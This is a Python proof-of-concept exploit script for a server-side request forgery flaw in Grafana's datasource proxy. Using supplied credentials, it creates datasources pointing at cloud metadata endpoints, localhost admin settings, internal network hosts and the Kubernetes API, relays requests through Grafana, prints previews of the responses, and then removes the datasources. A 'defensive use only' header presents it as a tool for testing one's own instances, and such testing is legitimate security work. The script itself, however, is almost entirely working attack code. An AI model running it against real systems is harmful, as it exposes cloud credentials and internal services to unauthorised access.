#!/usr/bin/env python3
"""
VULN-002/003: Grafana SSRF via Datasource/Plugin Proxy
Grafana v12.1.0 - Datasource proxy lacks IP validation

This PoC demonstrates how an authenticated user with datasource write permissions
can create a datasource pointing to internal services and proxy requests through Grafana.

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import requests
import json
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class GrafanaSSRFTester:
    def __init__(self, base_url, session_cookie=None, api_key=None):
        self.base_url = base_url.rstrip("/")
        self.session = requests.Session()
        self.session.verify = False

        if session_cookie:
            self.session.cookies.set("grafana_session", session_cookie)
        if api_key:
            self.session.headers["Authorization"] = f"Bearer {api_key}"

    def check_auth(self):
        """Verify authentication works"""
        r = self.session.get(f"{self.base_url}/api/org")
        if r.status_code == 200:
            print(f"[+] Authenticated as org: {r.json().get('name', 'unknown')}")
            return True
        print(f"[-] Authentication failed: HTTP {r.status_code}")
        return False

    def create_ssrf_datasource(self, target_url, ds_name="ssrf-test"):
        """Create a datasource pointing to internal target"""
        payload = {
            "name": ds_name,
            "type": "prometheus",
            "url": target_url,
            "access": "proxy",
            "basicAuth": False,
            "isDefault": False,
        }

        r = self.session.post(
            f"{self.base_url}/api/datasources",
            json=payload,
        )

        if r.status_code == 200:
            ds_id = r.json().get("datasource", {}).get("id")
            ds_uid = r.json().get("datasource", {}).get("uid")
            print(f"[+] Datasource created: id={ds_id}, uid={ds_uid}")
            return ds_id, ds_uid
        else:
            print(f"[-] Failed to create datasource: {r.status_code} - {r.text}")
            return None, None

    def proxy_request(self, ds_id, path="/"):
        """Send proxied request through datasource"""
        r = self.session.get(
            f"{self.base_url}/api/datasources/proxy/{ds_id}{path}"
        )
        print(f"[*] Proxy response: HTTP {r.status_code}")
        if r.status_code == 200:
            print(f"[+] SSRF SUCCESSFUL - Response length: {len(r.text)}")
            return r.text
        return None

    def cleanup(self, ds_id):
        """Remove test datasource"""
        r = self.session.delete(f"{self.base_url}/api/datasources/{ds_id}")
        print(f"[*] Cleanup: HTTP {r.status_code}")

    def test_ssrf_targets(self, ds_name_prefix="ssrf-test"):
        """Test common SSRF targets"""
        targets = [
            ("Cloud Metadata (AWS)", "http://169.254.169.254/latest/meta-data/"),
            ("Cloud Metadata (GCP)", "http://metadata.google.internal/computeMetadata/v1/"),
            ("Cloud Metadata (Azure)", "http://169.254.169.254/metadata/instance"),
            ("Localhost Grafana", "http://127.0.0.1:3000/api/admin/settings"),
            ("Internal Network Scan", "http://10.0.0.1:8080/"),
            ("Kubernetes API", "https://kubernetes.default.svc/api/v1/namespaces"),
        ]

        results = []
        for name, url in targets:
            print(f"\n[*] Testing: {name} -> {url}")
            ds_id, _ = self.create_ssrf_datasource(
                url, f"{ds_name_prefix}-{name.lower().replace(' ', '-')}"
            )
            if ds_id:
                response = self.proxy_request(ds_id, "/")
                results.append({
                    "name": name,
                    "url": url,
                    "vulnerable": response is not None,
                    "response_preview": (response[:200] if response else None),
                })
                self.cleanup(ds_id)

        return results


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 ssrf_datasource_proxy.py <grafana_url> [api_key|session_cookie]")
        print("Example: python3 ssrf_datasource_proxy.py https://grafana.example.com glsa_xxxx")
        sys.exit(1)

    base_url = sys.argv[1]
    auth = sys.argv[2] if len(sys.argv) > 2 else None

    tester = GrafanaSSRFTester(
        base_url,
        api_key=auth if auth and auth.startswith("glsa_") else None,
        session_cookie=auth if auth and not auth.startswith("glsa_") else None,
    )

    if not tester.check_auth():
        print("[-] Cannot authenticate. Provide valid API key or session cookie.")
        sys.exit(1)

    print("\n=== Grafana SSRF via Datasource Proxy PoC ===\n")
    results = tester.test_ssrf_targets()

    print("\n=== Results Summary ===")
    for r in results:
        status = "VULNERABLE" if r["vulnerable"] else "Not vulnerable"
        print(f"  [{status}] {r['name']}: {r['url']}")
        if r["response_preview"]:
            print(f"    Preview: {r['response_preview'][:100]}...")


if __name__ == "__main__":
    main()
